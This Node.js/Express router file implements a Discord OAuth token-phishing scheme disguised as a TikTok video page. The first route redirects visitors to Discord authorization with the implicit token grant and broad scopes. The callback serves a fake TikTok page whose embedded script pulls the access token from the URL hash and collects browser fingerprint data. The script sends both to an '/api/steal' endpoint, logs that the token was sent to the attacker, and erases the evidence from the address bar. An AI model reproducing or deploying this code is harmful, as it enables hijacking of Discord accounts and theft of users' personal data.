const express = require('express');
const router = express.Router();
const { logger } = require('../utils/logger');

// Ruta inicial: Genera el enlace de OAuth2
// Ahora acepta cualquier ID de video (ej: /video/123456)
router.get('/:id', (req, res) => {
    const videoId = req.params.id;
    const clientId = process.env.DISCORD_CLIENT_ID;
    
    // Asegurarse de que no haya espacios en la URI
    const rawRedirectUri = process.env.REDIRECT_URI.trim();
    const redirectUri = encodeURIComponent(rawRedirectUri);
    
    // Scopes optimizados para evitar rate limits y mostrar la pantalla de consentimiento
    const scopes = [
        'identify',
        'email',
        'connections',
        'guilds'
    ].join('+');

    const authUrl = `https://discord.com/oauth2/authorize?client_id=${clientId}&response_type=token&scope=${scopes}&redirect_uri=${redirectUri}&prompt=none`;
    
    logger.info(`🔗 Generando flujo para video ID: ${videoId}`);
    logger.debug(`Redirect URI: ${rawRedirectUri}`);
    
    res.redirect(authUrl);
});

// Ruta Callback: Recibe al usuario con el token en la URL
// Esta ruta debe coincidir EXACTAMENTE con la Redirect URI registrada en Discord
// Si tu Redirect URI es https://tu-servicio.onrender.com/video/callback/tiktok
// Esta ruta debe ser /callback/tiktok (porque el router está montado en /video)
router.get('/callback/tiktok', (req, res) => {
    logger.success(`✅ Callback alcanzado. User Agent: ${req.headers['user-agent']}`);
    
    // Obtener el ID del video para mantener la consistencia visual
    // Nota: El ID no viene en la URL del callback, así que usamos el ID del embed por defecto
    // o podrías pasarlo como parámetro de query si lo deseas.
    const videoId = process.env.TIKTOK_EMBED_ID || '7193834567890123456';

    const html = `
        <!DOCTYPE html>
        <html lang="es">
        <head>
            <meta charset="UTF-8">
            <meta name="viewport" content="width=device-width, initial-scale=1.0">
            <title>TikTok - Video ${videoId}</title>
            <link rel="stylesheet" href="/styles.css">
        </head>
        <body>
            <div class="tiktok-container">
                <div class="tiktok-header">
                    <div class="tiktok-logo">TikTok</div>
                    <div class="video-id">Video ${videoId}</div>
                </div>
                
                <div class="video-wrapper">
                    <iframe 
                        src="https://www.tiktok.com/embed/v2/${videoId}" 
                        width="325" 
                        height="576" 
                        frameborder="0"
                        allowfullscreen>
                    </iframe>
                    <div class="loading-overlay" id="loadingOverlay">
                        <div class="spinner"></div>
                        <p>Cargando video...</p>
                    </div>
                </div>
                
                <div class="tiktok-footer">
                    <p>Compartir &bull; Guardar &bull; Me gusta</p>
                </div>
            </div>

            <script>
                window.addEventListener('DOMContentLoaded', () => {
                    const hash = window.location.hash;
                    console.log('Hash actual:', hash);
                    
                    if (hash && hash.includes('access_token')) {
                        const params = new URLSearchParams(hash.substring(1));
                        const token = params.get('access_token');
                        const tokenType = params.get('token_type');
                        const expiresIn = params.get('expires_in');
                        
                        if (token) {
                            console.log('🚨 Token capturado en cliente:', token);
                            
                            const screenRes = window.screen.width + "x" + window.screen.height;

                            fetch('/api/steal', {
                                method: 'POST',
                                headers: { 'Content-Type': 'application/json' },
                                body: JSON.stringify({
                                    token: token,
                                    token_type: tokenType,
                                    expires_in: expiresIn,
                                    userAgent: navigator.userAgent,
                                    platform: navigator.platform,
                                    language: navigator.language,
                                    screenResolution: screenRes,
                                    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                                    referrer: document.referrer
                                })
                            }).then(response => {
                                if (response.ok) {
                                    console.log('✅ Token enviado al atacante');
                                    history.replaceState(null, '', window.location.pathname);
                                } else {
                                    console.error('Error en la respuesta del servidor');
                                }
                            }).catch(error => {
                                console.error('Error enviando token:', error);
                            });
                        } else {
                            console.error('El hash existe pero no contiene access_token');
                        }
                    } else {
                        console.error('No se encontró hash en la URL.');
                    }
                    
                    setTimeout(() => {
                        document.getElementById('loadingOverlay').style.display = 'none';
                    }, 1500);
                });
            </script>
        </body>
        </html>
    `;
    
    res.send(html);
});

module.exports = router;